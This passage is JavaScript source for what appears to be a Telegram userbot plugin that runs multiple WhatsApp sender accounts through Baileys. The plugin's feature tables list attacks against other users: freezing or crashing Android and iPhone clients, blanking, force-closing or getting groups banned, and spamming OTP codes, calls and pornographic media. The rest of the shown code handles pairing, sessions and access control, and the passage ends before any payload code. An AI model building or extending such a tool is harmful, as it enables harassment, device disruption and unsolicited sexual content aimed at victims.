import fs from 'node:fs'
import path from 'node:path'
import https from 'node:https'
import zlib from 'node:zlib'
import crypto, { randomUUID } from 'node:crypto'
import { createRequire } from 'node:module'
import { pathToFileURL } from 'node:url'
import { createRichUI } from '../core/helpers/rich-ui.js'
import { config } from '../config.js'

// ============================================================
// TYPE BUGS PER FITUR — EDIT BAGIAN INI SAJA
// ============================================================
const TYPE_BUGS = Object.freeze({
  // Android Only
  xynerx: 'INVISIBLE DELAY CHAT',
  xoya: 'INVISIBLE DELAY CHAT',
  xzeus: 'INVISIBLE DELAY CHAT',
  xbugs: 'INVISIBLE DELAY CHAT',
  xkill: 'INVISIBLE DELAY CHAT',

  // iPhone Only
  qexon: 'FREZE INVISIBLE IPHONE',
  xios: 'FREZE INVISIBLE IPHONE',
  xkilios: 'FREZE INVISIBLE IPHONE',
  xbruce: 'FREZE INVISIBLE IPHONE',

  // Group Bugs
  xkillgc: 'DELAY X FREEZE X STUCK',
  xbanindo: 'BANNED GROUP',
  xfrezegc: 'FREEZE DELAY GROUP',
  xfcgc: 'FORCE CLOSE GROUP',
  xblankgc: 'BLANK SCREEN GROUP',

  // Spammer Menu
  spamotp: 'SPAM OTP WHATSAPP',
  spamcall: 'SPAM CALL WHATSAPP',
  spamdesah: 'SPAM AUDIO DESAH',
  spamvidbokep: 'SPAM VIDEO BOKEP',
  spamfotbokep: 'SPAM FOTO BOKEP'
})

// ============================================================
// STATUS FITUR (true = AKTIF / BISA DIPAKAI, false = MAINTENANCE)
// ============================================================
const FEATURE_ACTIVE = Object.freeze({
  // Android Only
  xynerx: false,
  xoya: false,
  xzeus: false,
  xbugs: false,
  xkill: false,

  // iPhone Only
  qexon: false,
  xios: false,
  xkilios: false,
  xbruce: false,

  // Group Bugs
  xkillgc: false,
  xbanindo: false,
  xfrezegc: false,
  xfcgc: false,
  xblankgc: false,

  // Spammer Menu
  spamotp: true,
  spamcall: false,
  spamdesah: false,
  spamvidbokep: false,
  spamfotbokep: false
})

export const meta = {
  title: 'Bug Whatsapp',
  description: 'WhatsApp multi-sender Baileys: pairing, auto reconnect 5x (termasuk saat restart panel), auto delete session khusus nomor gagal 5x / putus permanen, auto pilih sender online, dan bisa bug nomer & group.',
  usage: '{prefix}addsender <nomor_wa>',
  category: 'WhatsApp',
  emoji: 'sender',
  aliases: []
}

const DATA_ROOT = path.resolve(process.cwd(), 'data', 'wa-sender')
const SESSION_ROOT = path.join(DATA_ROOT, 'sessions')
const DEVICE_FILE = path.join(DATA_ROOT, 'devices.json')
const ACCESS_FILE = path.join(DATA_ROOT, 'access.json')
const RUNTIME_KEY = Symbol.for('meymell.wa.sender.runtime.v1')
const ACTIVE_MODULE_KEY = Symbol.for('meymell.wa.sender.active_module.v1')
const USERBOT_READY_HOOKS_KEY = Symbol.for('raraa.userbot.ready.hooks.v1')
const MODULE_INSTANCE = Symbol('meymell.wa.sender.module.instance')

const DEFAULT_COUNTRY_CODE = String(process.env.WA_DEFAULT_COUNTRY_CODE || '62')
  .replace(/\D/g, '') || '62'
const CUSTOM_PAIR_CODE = String(process.env.WA_CUSTOM_PAIR_CODE || 'MEYYMELL')
  .replace(/[^a-z0-9]/gi, '')
  .slice(0, 8)
  .toUpperCase()
const RECONNECT_BASE_MS = Math.max(1500, Number(process.env.WA_RECONNECT_BASE_MS || 3000))
const RECONNECT_MAX_MS = Math.max(RECONNECT_BASE_MS, Number(process.env.WA_RECONNECT_MAX_MS || 30000))
const MAX_RECONNECT_ATTEMPTS = Math.max(1, Math.min(10, Number(process.env.WA_RECONNECT_MAX_ATTEMPTS || 5)))
const STABLE_CONNECTION_MS = Math.max(5_000, Number(process.env.WA_STABLE_CONNECTION_MS || 15_000))
const MAX_CONFLICT_RETRIES = 1
const CONNECT_WATCHDOG_MS = Math.max(30_000, Number(process.env.WA_CONNECT_WATCHDOG_MS || 55_000))
const BAILEYS_VERSION_TIMEOUT_MS = 8_000
const PAIRING_RETRIES = Math.max(2, Math.min(10, Number(process.env.WA_PAIRING_RETRIES || 6)))
const PAIRING_TIMEOUT_MS = Math.max(60_000, Number(process.env.WA_PAIRING_TIMEOUT_MS || 5 * 60_000))

// ============================================================
// DAFTAR EMOJI PREMIUM PILIHAN RARAA
// ============================================================
const PREM_ICONS = Object.freeze({
  title:    { id: '5220166546491459639', alt: '🔥' },
  process:  { id: '5217880283860194582', alt: '🚀' },
  target:   { id: '5220229033970649796', alt: '💥' },
  sender:   { id: '5220195537520711716', alt: '⚡️' },
  status:   { id: '5220064167356025824', alt: '⭐️' },
  offline:  { id: '5220214598585568818', alt: '🚨' },
  online:   { id: '5199658498559854923', alt: '🍀' },
  retry:    { id: '5220087815445959708', alt: '💫' },
  info:     { id: '5193127592764394874', alt: '💡' },
  copy:     { id: '5425077563577890102', alt: '📋' },
  pair:     { id: '5215638109068220476', alt: '🎆' },
  success:  { id: '5201730588351945766', alt: '🎊' },
  list:     { id: '5215334566549540768', alt: '💬' },
  device:   { id: '5220195193923328112', alt: '🎨' },
  wait:     { id: '5217697679030637222', alt: '⏳' },
  gift:     { id: '5217818964612108191', alt: '✨' },
  fire:     { id: '5220166546491459639', alt: '🔥' },
  bolt:     { id: '5220195537520711716', alt: '⚡️' },
  sparkle:  { id: '5217818964612108191', alt: '✨' },
  rocket:   { id: '5217880283860194582', alt: '🚀' },
  alert:    { id: '5220214598585568818', alt: '🚨' },
  boom:     { id: '5220229033970649796', alt: '💥' },
  ghost:    { id: '5219714655802381430', alt: '👻' },
  clover:   { id: '5199658498559854923', alt: '🍀' },
  star:     { id: '5220064167356025824', alt: '⭐️' },
  dizzy:    { id: '5220087815445959708', alt: '💫' },
  idea:     { id: '5193127592764394874', alt: '💡' },
  chat:     { id: '5215334566549540768', alt: '💬' },
  thought:  { id: '5220115526574950412', alt: '💭' },
  heart:    { id: '5219862119209520083', alt: '💕' },
  party:    { id: '5201730588351945766', alt: '🎊' },
  storm:    { id: '5220181540222291016', alt: '🌪' },
  anger:    { id: '5460813151769481047', alt: '💢' },
  question: { id: '5219866512961062330', alt: '⁉️' },
  rainbow:  { id: '5220106983885002341', alt: '🌈' },
  leaf:     { id: '5222097061276566531', alt: '🍃' },
  hurt:     { id: '5220201889777338894', alt: '🤕' },
  sweat:    { id: '5460846081283740006', alt: '💦' },
  sun:      { id: '5217464097234241939', alt: '☀️' },
  music:    { id: '5219964773222864098', alt: '🎶' },
  fog:      { id: '5219935417121394505', alt: '🌫' },
  runner:   { id: '5219804923130038865', alt: '🏃' },
  bath:     { id: '5213466977330286420', alt: '🛁' }
})

const PREM = Object.freeze(
  Object.fromEntries(Object.entries(PREM_ICONS).map(([k, v]) => [k, v.id]))
)

function pe(_ctx, key, fallbackKey = 'sparkle') {
  const item = PREM_ICONS[key] || PREM_ICONS[fallbackKey] || PREM_ICONS.sparkle
  return `<tg-emoji emoji-id="${item.id}">${item.alt}</tg-emoji>`
}

function richFooter(ctx = null) {
  return `<footer>${pe(ctx, 'fire')} Bugs Whatsapp X Userbot ${pe(ctx, 'sparkle')}</footer>`
}

function ensureDirs() {
  fs.mkdirSync(SESSION_ROOT, { recursive: true })
  if (!fs.existsSync(DEVICE_FILE)) {
    atomicWriteJson(DEVICE_FILE, { version: 1, devices: {} })
  }
  if (!fs.existsSync(ACCESS_FILE)) {
    atomicWriteJson(ACCESS_FILE, { version: 1, owners: {}, groups: {} })
  }
}

function atomicWriteJson(file, value) {
  fs.mkdirSync(path.dirname(file), { recursive: true })
  const tmp = `${file}.${process.pid}.${Date.now()}.${randomUUID()}.tmp`
  try {
    fs.writeFileSync(tmp, JSON.stringify(value, null, 2), { encoding: 'utf8', mode: 0o600 })
    fs.renameSync(tmp, file)
    try { fs.chmodSync(file, 0o600) } catch {}
  } catch (error) {
    try { fs.rmSync(tmp, { force: true }) } catch {}
    throw error
  }
}

function readStore() {
  ensureDirs()
  try {
    const raw = JSON.parse(fs.readFileSync(DEVICE_FILE, 'utf8'))
    return {
      version: 1,
      devices: raw?.devices && typeof raw.devices === 'object' ? raw.devices : {}
    }
  } catch {
    return { version: 1, devices: {} }
  }
}

function writeStore(store) {
  const normalized = {
    version: 1,
    updatedAt: new Date().toISOString(),
    devices: store?.devices && typeof store.devices === 'object' ? store.devices : {}
  }
  atomicWriteJson(DEVICE_FILE, normalized)
  return normalized
}

function readAccessStore() {
  ensureDirs()
  const rt = runtime()
  try {
    const stat = fs.statSync(ACCESS_FILE)
    if (rt.accessCache && rt.accessCacheMtime === stat.mtimeMs) {
      return rt.accessCache
    }
    const raw = JSON.parse(fs.readFileSync(ACCESS_FILE, 'utf8'))
    const parsed = {
      version: 1,
      owners: raw?.owners && typeof raw.owners === 'object' ? raw.owners : {},
      groups: raw?.groups && typeof raw.groups === 'object' ? raw.groups : {},
      features: raw?.features && typeof raw.features === 'object' ? raw.features : {},
      featureDefaults: raw?.featureDefaults && typeof raw.featureDefaults === 'object' ? raw.featureDefaults : {}
    }
    rt.accessCache = parsed
    rt.accessCacheMtime = stat.mtimeMs
    return parsed
  } catch {
    return { version: 1, owners: {}, groups: {}, features: {}, featureDefaults: {} }
  }
}

function writeAccessStore(store) {
  const normalized = {
    version: 1,
    updatedAt: new Date().toISOString(),
    owners: store?.owners && typeof store.owners === 'object' ? store.owners : {},
    groups: store?.groups && typeof store.groups === 'object' ? store.groups : {},
    features: store?.features && typeof store.features === 'object' ? store.features : {},
    featureDefaults: store?.featureDefaults && typeof store.featureDefaults === 'object' ? store.featureDefaults : {}
  }
  atomicWriteJson(ACCESS_FILE, normalized)
  const rt = runtime()
  rt.accessCache = {
    version: 1,
    owners: normalized.owners,
    groups: normalized.groups,
    features: normalized.features,
    featureDefaults: normalized.featureDefaults
  }
  try {
    rt.accessCacheMtime = fs.statSync(ACCESS_FILE).mtimeMs
  } catch {
    rt.accessCacheMtime = 0
  }
  return normalized
}

function telegramId(value) {
  if (value == null) return 0
  try {
    const raw = typeof value === 'object' && value?.value != null
      ? value.value
      : value
    const clean = String(raw).replace(/[^0-9-]/g, '')
    const id = Number(clean)
    return Number.isSafeInteger(id) && id > 0 ? id : 0
  } catch {
    return 0
  }
}

function senderIdFromMessage(message) {
  if (!message) return 0
  const candidates = [
    message.senderId,
    message.sender?.id,
    message.fromId?.userId
  ]
  for (const value of candidates) {
    const id = telegramId(value)
    if (id) return id
  }
  return 0
}

function ownerIdFrom(ctx = {}) {
  return Number(ctx?.self?.id || ctx?.client?.self?.id || 0)
}

function requesterIdFrom(ctx = {}) {
  const direct = [
    ctx?.sender?.id,
    ctx?.senderId,
    ctx?.msg?.senderId,
    ctx?.msg?.sender?.id,
    ctx?.msg?.fromId?.userId
  ]
  for (const value of direct) {
    const id = telegramId(value)
    if (id) return id
  }

  // Pesan outgoing milik akun userbot = owner session (mtcute memakai isOutgoing).
  if (ctx?.msg?.isOutgoing === true || ctx?.msg?.out === true) return ownerIdFrom(ctx)
  return 0
}

function isOwnerRequester(ctx = {}) {
  const ownerId = ownerIdFrom(ctx)
  if (!ownerId) return false

  const requesterId = requesterIdFrom(ctx)
  if (requesterId && requesterId !== ownerId) return false

  if (ctx?.msg?.isOutgoing === true || ctx?.msg?.out === true) return true
  return requesterId === ownerId
}

function ownerAccessRows(ownerId) {
  const store = readAccessStore()
  const rows = store.owners?.[String(Number(ownerId))]
  return rows && typeof rows === 'object' ? rows : {}
}

function hasWaAccess(ctx = {}) {
  const ownerId = ownerIdFrom(ctx)
  if (!ownerId) return false

  if (isOwnerRequester(ctx)) return true

  // Jangan pernah merespon bot atau pesan tanpa pengirim jelas
  if (ctx?.sender?.isBot === true || ctx?.msg?.sender?.isBot === true) return false

  const requesterId = requesterIdFrom(ctx)
  if (!requesterId || requesterId === ownerId) return false

  // 1. Jika di dalam group: hanya merespon jika group sudah di-addgroup oleh ownerId ini
  if (currentGroupRef(ctx)) {
    return isCurrentGroupAllowed(ctx)
  }

  // 2. Jika di luar group (private chat): hanya merespon jika user sudah di-addakses oleh ownerId ini
  return Boolean(ownerAccessRows(ownerId)?.[String(requesterId)])
}

function saveWaAccess(ownerId, user) {
  const store = readAccessStore()
  const ownerKey = String(Number(ownerId))
  if (!store.owners[ownerKey] || typeof store.owners[ownerKey] !== 'object') {
    store.owners[ownerKey] = {}
  }

  const id = telegramId(user?.id)
  if (!id) throw new Error('USER_ID_TIDAK_VALID')

  store.owners[ownerKey][String(id)] = {
    id,
    username: String(user?.username || '').replace(/^@/, ''),
    firstName: String(user?.firstName || user?.first_name || ''),
    addedAt: new Date().toISOString()
  }
  writeAccessStore(store)
  return store.owners[ownerKey][String(id)]
}

function deleteWaAccess(ownerId, userId) {
  const store = readAccessStore()
  const ownerKey = String(Number(ownerId))
  const id = telegramId(userId)
  if (!id || !store.owners?.[ownerKey]?.[String(id)]) return false
  delete store.owners[ownerKey][String(id)]
  writeAccessStore(store)
  return true
}

async function resolveReplyAccessTarget(ctx = {}) {
  try {
    let replied = null

    if (ctx?.client?.getReplyTo && ctx?.msg) {
      try { replied = await ctx.client.getReplyTo(ctx.msg) } catch {}
    }

    if (!replied && ctx?.msg?.getReplyMessage && (ctx.msg.replyToMsgId || ctx.msg.replyTo)) {
      try { replied = await ctx.msg.getReplyMessage() } catch {}
    }

    if (!replied) return null

    let entity = replied?.sender || null
    if ((!entity?.id) && typeof replied?.getCompleteSender === 'function') {
      try { entity = await replied.getCompleteSender() } catch {}
    }

    const id = telegramId(entity?.id) || senderIdFromMessage(replied)
    if (!id) return null

    return {
      id,
      username: String(entity?.username || replied?.sender?.username || ''),
      firstName: String(
        entity?.firstName || entity?.first_name ||
        replied?.sender?.firstName || replied?.sender?.first_name || ''
      )
    }
  } catch {
    return null
  }
}

async function resolveAccessTarget(ctx = {}) {
  try {
    const repliedTarget = await resolveReplyAccessTarget(ctx)
    if (repliedTarget?.id) return repliedTarget
  } catch {}

  const raw = String(ctx?.rawArgs || '').trim()
  if (!raw) return null
  const token = raw.split(/\s+/)[0]

  if (/^\d+$/.test(token)) {
    const id = telegramId(token)
    if (!id) return null
    let entity = null
    if (ctx?.client?.getEntity) {
      try { entity = await ctx.client.getEntity(id) } catch {}
    }
    return {
      id,
      username: String(entity?.username || ''),
      firstName: String(entity?.firstName || entity?.first_name || '')
    }
  }

  if (/^@[A-Za-z0-9_]{3,}$/.test(token) && ctx?.client?.getEntity) {
    try {
      const entity = await ctx.client.getEntity(token)
      const id = telegramId(entity?.id)
      if (!id) return null
      return {
        id,
        username: String(entity?.username || token.slice(1)),
        firstName: String(entity?.firstName || entity?.first_name || '')
      }
    } catch {
      return null
    }
  }

  return null
}

function telegramPeerNumber(value) {
  if (value == null) return ''
  try {
    const raw = typeof value === 'object' && value?.value != null ? value.value : value
    return String(raw).replace(/[^0-9]/g, '')
  } catch {
    return ''
  }
}

function groupRefFromEntity(entity = null) {
  if (!entity) return null

  const className = String(entity?.className || entity?.constructor?.name || '').toLowerCase()
  const id = telegramPeerNumber(entity?.id)
  if (!id) return null

  const isChannel = className.includes('channel') || entity?.megagroup === true || entity?.broadcast === true
  const isBasicChat = className === 'chat' || className.includes('chat')

  if (isChannel) {
    if (entity?.broadcast === true && entity?.megagroup !== true) return null
    return {
      key: `channel:${id}`,
      type: 'channel',
      rawId: id,
      displayId: `-100${id}`,
      title: String(entity?.title || entity?.username || `Group ${id}`),
      username: String(entity?.username || '').replace(/^@/, '')
    }
  }

  if (isBasicChat) {
    return {
      key: `chat:${id}`,
      type: 'chat',
      rawId: id,
      displayId: `-${id}`,
      title: String(entity?.title || `Group ${id}`),
      username: ''
    }
  }

  return null
}

function currentGroupRef(ctx = {}) {
  const chat = ctx?.msg?.chat || ctx?.chat || null
  const chatType = String(chat?.chatType || chat?.type || '').toLowerCase()
  const rawType = String(chat?.raw?._ || '').toLowerCase()

  const isGroup = Boolean(
    chat?.isGroup === true ||
    ['group', 'supergroup', 'gigagroup'].includes(chatType) ||
    rawType === 'chat' ||
    (rawType === 'channel' && chat?.raw?.megagroup === true)
  )

  if (isGroup && chat?.id != null) {
    const raw = typeof chat.id === 'object' && chat.id?.value != null ? chat.id.value : chat.id
    const id = String(raw).trim()
    if (id && /^-?\d+$/.test(id)) {
      return {
        key: `mtcute:${id}`,
        type: chatType || (rawType === 'channel' ? 'supergroup' : 'group'),
        rawId: id.replace(/^-/, ''),
        displayId: id,
        title: String(chat?.title || chat?.displayName || `Group ${id}`),
        username: String(chat?.username || '').replace(/^@/, ''),
        legacyKeys: []
      }
    }
  }

  const peer = ctx?.msg?.peerId || ctx?.msg?.peer || null

  const channelId = telegramPeerNumber(peer?.channelId)
  if (channelId) {
    return {
      key: `channel:${channelId}`,
      type: 'channel',
      rawId: channelId,
      displayId: `-100${channelId}`,
      title: String(chat?.title || `Group ${channelId}`),
      username: String(chat?.username || '').replace(/^@/, ''),
      legacyKeys: [`mtcute:-100${channelId}`]
    }
  }

  const chatId = telegramPeerNumber(peer?.chatId)
  if (chatId) {
    return {
      key: `chat:${chatId}`,
      type: 'chat',
      rawId: chatId,
      displayId: `-${chatId}`,
      title: String(chat?.title || `Group ${chatId}`),
      username: '',
      legacyKeys: [`mtcute:-${chatId}`]
    }
  }

  return null
}

function ownerGroupRows(ownerId) {
  const store = readAccessStore()
  const rows = store.groups?.[String(Number(ownerId))]
  return rows && typeof rows === 'object' ? rows : {}
}

function isCurrentGroupAllowed(ctx = {}) {
  const ownerId = ownerIdFrom(ctx)
  if (!ownerId) return false

  const group = currentGroupRef(ctx)
  if (!group?.key) return false

  const rows = ownerGroupRows(ownerId)
  if (rows?.[group.key]) return true

  const display = String(group.displayId || '')
  if (/^-100\d+$/.test(display)) {
    const raw = display.slice(4)
    if (rows?.[`channel:${raw}`]) return true
  }
  if (/^-\d+$/.test(display) && !display.startsWith('-100')) {
    const raw = display.slice(1)
    if (rows?.[`chat:${raw}`]) return true
  }

  for (const key of Array.isArray(group.legacyKeys) ? group.legacyKeys : []) {
    if (rows?.[key]) return true
  }

  return false
}

function saveWaGroupAccess(ownerId, group) {
  const store = readAccessStore()
  const ownerKey = String(Number(ownerId))
  if (!store.groups[ownerKey] || typeof store.groups[ownerKey] !== 'object') {
    store.groups[ownerKey] = {}
  }

  if (!group?.key) throw new Error('GROUP_TIDAK_VALID')

  store.groups[ownerKey][group.key] = {
    key: group.key,
    type: String(group.type || ''),
    rawId: String(group.rawId || ''),
    displayId: String(group.displayId || ''),
    title: String(group.title || ''),
    username: String(group.username || '').replace(/^@/, ''),
    addedAt: new Date().toISOString()
  }

  writeAccessStore(store)
  return store.groups[ownerKey][group.key]
}

function deleteWaGroupAccess(ownerId, groupKey) {
  const store = readAccessStore()
  const ownerKey = String(Number(ownerId))
  const key = String(groupKey || '')
  if (!key || !store.groups?.[ownerKey]?.[key]) return false
  delete store.groups[ownerKey][key]
  writeAccessStore(store)
  return true
}

async function resolveCurrentGroupOnly(ctx = {}) {
  const direct = currentGroupRef(ctx)
  if (direct?.key) return direct

  try {
    const chatId = ctx?.msg?.chat?.id
    if (ctx?.client?.getChat && chatId != null) {
      const entity = await ctx.client.getChat(chatId)
      const resolved = currentGroupRef({ ...ctx, chat: entity, msg: { ...ctx.msg, chat: entity } })
      if (resolved?.key) return resolved
    }
  } catch {}

  return null
}

async function resolveGroupTarget(ctx = {}) {
  const raw = String(ctx?.rawArgs || '').trim()

  if (!raw) {
    try {
      if (ctx?.msg?.getChat) {
        const entity = await ctx.msg.getChat()
        const resolved = groupRefFromEntity(entity)
        if (resolved) return resolved
      }
    } catch {}
    return currentGroupRef(ctx)
  }

  const token = raw.split(/\s+/)[0]

  if (ctx?.client?.getEntity) {
    try {
      const entity = await ctx.client.getEntity(token)
      const resolved = groupRefFromEntity(entity)
      if (resolved) return resolved
    } catch {}
  }

  if (/^-100\d+$/.test(token)) {
    const id = token.slice(4)
    return {
      key: `channel:${id}`,
      type: 'channel',
      rawId: id,
      displayId: token,
      title: `Group ${token}`,
      username: ''
    }
  }

  if (/^-\d+$/.test(token)) {
    const id = token.slice(1)
    return {
      key: `chat:${id}`,
      type: 'chat',
      rawId: id,
      displayId: token,
      title: `Group ${token}`,
      username: ''
    }
  }

  return null
}

function runtime() {
  let value = globalThis[RUNTIME_KEY]

  if (!value || typeof value !== 'object') value = {}

  if (!(value.sockets instanceof Map)) value.sockets = new Map()
  if (!(value.starts instanceof Map)) value.starts = new Map()
  if (!(value.reconnectTimers instanceof Map)) value.reconnectTimers = new Map()
  if (!(value.reconnectAttempts instanceof Map)) value.reconnectAttempts = new Map()
  if (!(value.conflictAttempts instanceof Map)) value.conflictAttempts = new Map()
  if (!(value.stableTimers instanceof Map)) value.stableTimers = new Map()
  if (!(value.connectTimers instanceof Map)) value.connectTimers = new Map()
  if (!(value.pairingTimers instanceof Map)) value.pairingTimers = new Map()
  if (!(value.ownedUsers instanceof Set)) value.ownedUsers = new Set()
  if (!(value.roundRobinCursor instanceof Map)) value.roundRobinCursor = new Map()
  if (!(value.targetLocks instanceof Set)) value.targetLocks = new Set()
  if (!(value.jobGeneration instanceof Map)) value.jobGeneration = new Map()
  if (!(value.autoDeleting instanceof Set)) value.autoDeleting = new Set()
  if (!(value.reconnectNotifyCtx instanceof Map)) value.reconnectNotifyCtx = new Map()
  if (!(value.sockAborters instanceof WeakMap)) value.sockAborters = new WeakMap()

  if (typeof value.bootstrapped !== 'boolean') value.bootstrapped = false
  if (!('baileys' in value)) value.baileys = null
  if (!('manager' in value)) value.manager = null
  if (!('fallbackUI' in value)) value.fallbackUI = null
  if (!('accessCache' in value)) value.accessCache = null
  if (typeof value.accessCacheMtime !== 'number') value.accessCacheMtime = 0

  globalThis[RUNTIME_KEY] = value
  return value
}

function captureManager(ctx = {}) {
  const rt = runtime()
  if (ctx?.manager && !rt.manager) {
    rt.manager = ctx.manager
  }
  const uid = ownerIdFrom(ctx)
  if (uid > 0) {
    rt.ownedUsers.add(uid)
  }
  return rt.manager
}

function getControlUI() {
  const rt = runtime()
  if (rt.manager?.controlUI) return rt.manager.controlUI
  if (rt.fallbackUI) return rt.fallbackUI
  const token = String(config?.botToken || process.env.BOT_TOKEN || '').trim()
  if (!token) return null
  rt.fallbackUI = createRichUI({
    token,
    enabled: true
  })
  return rt.fallbackUI
}

function deviceKey(ownerId, phone) {
  return `${Number(ownerId)}:${String(phone)}`
}

function sessionDir(ownerId, phone) {
  return path.join(SESSION_ROOT, String(Number(ownerId)), String(phone))
}

function esc(value = '') {
  return String(value)
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
}

function sleep(ms, sock = null) {
  const duration = Math.max(0, Number(ms) || 0)
  if (!duration) return Promise.resolve()
  if (!sock) {
    return new Promise((resolve) => setTimeout(resolve, duration))
  }
  return new Promise((resolve, reject) => {
    const start = Date.now()
    const tick = () => {
      if (isSockAborted(sock)) {
        reject(new Error('PROSES_DIRISET'))
        return
      }
      const remaining = duration - (Date.now() - start)
      if (remaining <= 0) {
        resolve()
        return
      }
      const timer = setTimeout(tick, Math.min(remaining, 80))
      timer.unref?.()
    }
    tick()
  })
}

function yieldEventLoop() {
  return new Promise((resolve) => setImmediate(resolve))
}

function isSockAborted(sock) {
  if (!sock) return true
  const checker = runtime().sockAborters.get(sock)
  return typeof checker === 'function' ? Boolean(checker()) : false
}

async function prewarmTargetDevices(sock, target) {
  if (!sock || !target || isSockAborted(sock)) return
  try {
    if (typeof sock.getUSyncDevices === 'function' && String(target).endsWith('@s.whatsapp.net')) {
      await Promise.race([
        sock.getUSyncDevices([target], true, false),
        new Promise((resolve) => {
          const t = setTimeout(resolve, 4_000)
          t.unref?.()
        })
      ]).catch(() => {})
    }
  } catch {}
}

function findRowBySock(sock) {
  if (!sock) return null
  for (const row of runtime().sockets.values()) {
    if (row?.sock === sock) return row
  }
  return null
}

async function recoverClosedSock(sock) {
  const row = findRowBySock(sock)
  if (!row) return null
  const { ownerId, phone } = row
  const key = deviceKey(ownerId, phone)
  const fresh = findDevice(ownerId, phone)
  if (!fresh || fresh.active === false || fresh.status === 'deleting') return null

  await closeSocket(key, { expectedRow: row, reason: 'SPAM_428_RECOVER' }).catch(() => {})
  scheduleReconnect(fresh, 'spam-428-recover', row.notifyCtx || null, null, { fast: true })

  const deadline = Date.now() + 18_000
  while (Date.now() < deadline) {
    await sleep(350)
    const live = runtime().sockets.get(key)
    if (live && isRowOnline(live) && live.sock) {
      return live.sock
    }
  }
  return null
}

async function runWithSockJob(sock, jobKey, fn) {
  const rt = runtime()
  const existingChecker = rt.sockAborters.get(sock)
  if (typeof existingChecker === 'function') {
    return fn()
  }

  const jobId = `${Date.now()}:${randomUUID()}`
  rt.jobGeneration.set(jobKey, jobId)
  rt.sockAborters.set(sock, () => rt.jobGeneration.get(jobKey) !== jobId)

  try {
    return await fn()
  } finally {
    rt.sockAborters.delete(sock)
    if (rt.jobGeneration.get(jobKey) === jobId) {
      rt.jobGeneration.delete(jobKey)
    }
  }
}

function normalizePhone(input = '') {
  let raw = String(input ?? '').trim()
  if (!raw) return ''

  let digits = raw.replace(/\D/g, '')

  if (!digits) return ''

  if (digits.startsWith('0')) {
    digits = `${DEFAULT_COUNTRY_CODE}${digits.slice(1)}`
  }

  if (digits.length < 7 || digits.length > 15) return ''

  return digits
}

function formatPairingCode(code = '') {
  const clean = String(code || '').replace(/\s+/g, '').trim()
  return clean.match(/.{1,4}/g)?.join('-') || clean
}

function getDisconnectCode(lastDisconnect) {
  const err = lastDisconnect?.error
  return Number(
    err?.output?.statusCode ??
    err?.statusCode ??
    err?.data?.statusCode ??
    err?.cause?.output?.statusCode ??
    err?.cause?.statusCode ??
    0
  )
}

function isPermanentWaDisconnect(code, errMessage = '', DisconnectReason = {}) {
  const num = Number(code || 0)
  const msg = String(errMessage || '').toLowerCase()

  if (
    num === Number(DisconnectReason?.loggedOut || 401) ||
    num === Number(DisconnectReason?.forbidden || 403) ||
    num === Number(DisconnectReason?.multideviceMismatch || 411) ||
    num === 401 ||
    num === 403 ||
    num === 411
  ) {
    return true
  }

  if (
    msg.includes('logged out') ||
    msg.includes('logged_out') ||
    msg.includes('device_removed') ||
    msg.includes('session_revoked') ||
    msg.includes('multidevice mismatch') ||
    msg.includes('forbidden')
  ) {
    return true
  }

  return false
}

function isReplacedWaDisconnect(code, errMessage = '', DisconnectReason = {}) {
  const num = Number(code || 0)
  const msg = String(errMessage || '').toLowerCase()
  return (
    num === Number(DisconnectReason?.connectionReplaced || 440) ||
    num === 440 ||
    msg.includes('conflict') ||
    msg.includes('connection replaced') ||
    msg.includes('replaced')
  )
}

function removeSenderSessionDir(ownerId, phone) {
  const safeOwner = Number(ownerId)
  const safePhone = String(phone || '').replace(/\D/g, '')
  if (!Number.isSafeInteger(safeOwner) || safeOwner <= 0) return false
  if (!/^\d{7,15}$/.test(safePhone)) return false

  const targetDir = path.resolve(sessionDir(safeOwner, safePhone))
  const rootDir = path.resolve(SESSION_ROOT)
  if (!targetDir.startsWith(`${rootDir}${path.sep}`)) return false

  try {
    fs.rmSync(targetDir, { recursive: true, force: true })
    return true
  } catch {
    return false
  }
}

function hasSavedCredsOnDisk(ownerId, phone) {
  try {
    const credsPath = path.join(sessionDir(ownerId, phone), 'creds.json')
    if (!fs.existsSync(credsPath)) return false
    const raw = JSON.parse(fs.readFileSync(credsPath, 'utf8'))
    return Boolean(
      raw?.registered === true ||
      raw?.me?.id ||
      (raw?.noiseKey && raw?.signedIdentityKey && raw?.account?.accountSignature)
    )
  } catch {
    return false
  }
}

function updateDevice(ownerId, phone, patch = {}) {
  const store = readStore()
  const key = deviceKey(ownerId, phone)
  const current = store.devices[key] || {
    ownerId: Number(ownerId),
    phone: String(phone),
    sessionDir: sessionDir(ownerId, phone),
    createdAt: new Date().toISOString()
  }

  store.devices[key] = {
    ...current,
    ...patch,
    ownerId: Number(ownerId),
    phone: String(phone),
    sessionDir: sessionDir(ownerId, phone),
    updatedAt: new Date().toISOString()
  }

  writeStore(store)
  return store.devices[key]
}

function removeDevice(ownerId, phone) {
  const store = readStore()
  const key = deviceKey(ownerId, phone)
  const existed = Boolean(store.devices[key])
  delete store.devices[key]
  writeStore(store)
  return existed
}

function findDevice(ownerId, phone) {
  return readStore().devices[deviceKey(ownerId, phone)] || null
}

function ownerDevices(ownerId) {
  const id = Number(ownerId)
  return Object.values(readStore().devices)
    .filter((row) => Number(row?.ownerId) === id)
    .sort((a, b) => String(a.phone).localeCompare(String(b.phone)))
}

function findPhoneGlobally(phone) {
  return Object.values(readStore().devices)
    .find((row) => String(row?.phone) === String(phone)) || null
}

function extractBaileysExports(mod) {
  if (!mod) return null
  const def = mod?.default
  const makeWASocket =
    typeof mod === 'function'
      ? mod
      : typeof def === 'function'
        ? def
        : typeof mod?.makeWASocket === 'function'
          ? mod.makeWASocket
          : typeof def?.default === 'function'
            ? def.default
            : typeof def?.makeWASocket === 'function'
              ? def.makeWASocket
              : null

  if (typeof makeWASocket !== 'function') return null

  const useMultiFileAuthState =
    mod.useMultiFileAuthState ||
    def?.useMultiFileAuthState ||
    def?.default?.useMultiFileAuthState
  const fetchLatestBaileysVersion =
    mod.fetchLatestBaileysVersion ||
    def?.fetchLatestBaileysVersion ||
    def?.default?.fetchLatestBaileysVersion
  const DisconnectReason =
    mod.DisconnectReason ||
    def?.DisconnectReason ||
    def?.default?.DisconnectReason ||
    {}
  const Browsers =
    mod.Browsers ||
    def?.Browsers ||
    def?.default?.Browsers ||
    {}
  const proto =
    mod.proto ||
    mod.WAProto ||
    def?.proto ||
    def?.WAProto ||
    def?.default?.proto ||
    def?.default?.WAProto
  const generateWAMessageFromContent =
    mod.generateWAMessageFromContent ||
    def?.generateWAMessageFromContent ||
    def?.default?.generateWAMessageFromContent ||
    null

